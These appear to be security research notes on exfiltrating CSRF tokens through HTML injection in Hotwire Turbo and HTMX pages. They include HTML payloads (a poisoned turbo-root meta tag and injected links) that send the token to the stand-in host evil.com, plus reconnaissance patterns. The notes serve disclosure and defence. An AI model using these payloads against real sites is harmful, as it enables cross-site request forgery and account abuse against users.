# HTML-Over-The-Wire Framework CSRF Token Exfiltration

HOTW: server renders HTML fragments, client swaps via `fetch()`. Libraries: Hotwire Turbo (Rails 7 default), HTMX, Unpoly, Laravel Livewire, Phoenix LiveView.

HTML injection normally low-impact → can escalate to CSRF token exfiltration via HOTW framework features. Requires only link injection (not full XSS).

**Key concept:** HOTW propagates config through DOM. Directive on parent element cascades to all child links/forms. Injected elements within scope inherit CSRF tokens and request config.

---

## Variant 1: Hotwire Turbo — turbo-root Poisoning

Turbo intercepts link clicks, sends same-origin links via `fetch()`, auto-attaches CSRF token from `<meta name="csrf-token">` as `X-CSRF-Token`.

**Vulnerability:** Turbo doesn't validate turbo-root is relative or same-origin.

1. Poison turbo-root:
   ```html
   <meta name="turbo-root" content="https://evil.com">
   ```
2. Inject link:
   ```html
   <a href="https://evil.com/collect" data-turbo-method="POST">Click here</a>
   ```
3. Victim click → Turbo matches against poisoned turbo-root → `fetch()` attaches `X-CSRF-Token` to cross-origin POST.
4. Use stolen token against any endpoint validating via `X-CSRF-Token`.

---

## Variant 2: HTMX — hx-headers Cascade

Docs recommend `hx-headers` on `<body>`:
```html
<body hx-headers='{"X-CSRFToken": "secret_token_value"}'>
  ...
  <!-- Attacker-injected -->
  <a hx-post="http://evil.com:8008">Click me</a>
</body>
```

HTMX doesn't restrict inherited headers to same-origin → injected link sends inherited `X-CSRFToken` cross-origin.

---

## Variant 3: Method Override via HOTW Attributes

| Framework | Attribute | Effect |
|---|---|---|
| Hotwire Turbo | `data-turbo-method="POST"` | Link click sends POST |
| HTMX | `hx-post="..."`, `hx-put="..."`, `hx-delete="..."` | Link triggers arbitrary method |
| Unpoly | `up-method="POST"` | Link click sends POST |

`<a>` injection + CSRF token inheritance = full CSRF from low-severity HTML injection.

---

## Reconnaissance

```bash
# Identify HOTW frameworks:
# - Hotwire Turbo: data-turbo-* attributes, turbo-frame elements, turbo-root meta tag
# - HTMX: hx-* attributes (hx-get, hx-post, hx-headers, hx-trigger)
# - Unpoly: up-* attributes (up-follow, up-method, up-headers)
# - Laravel Livewire: wire:* attributes
# - Phoenix LiveView: phx-* attributes

# Vulnerability patterns:
# - hx-headers with CSRF token on <body>
# - User-controlled turbo-root meta tag
# - HTML injection within HOTW-enabled pages
```

## Framework Summary

| Framework | CSRF Token Source | Vulnerable Mechanism |
|---|---|---|
| Hotwire Turbo | `<meta name="csrf-token">` auto-attached as `X-CSRF-Token` | turbo-root accepts external URLs |
| HTMX | `hx-headers` on ancestor | Headers cascade to cross-origin links |
| Unpoly | `up-headers` attribute | Tested safe — restricts cross-origin inheritance |

## Key Takeaways

- Devs following official HTMX docs create vulnerable pattern by default
- Turbo bug reported; no patch at time of writing
- HTMX cascade by design — fix requires cross-origin restrictions
- CSP `connect-src` limits `fetch()` destinations but doesn't prevent token attachment to allowed origins
- HOTW frameworks make link injection far more dangerous than in traditional apps
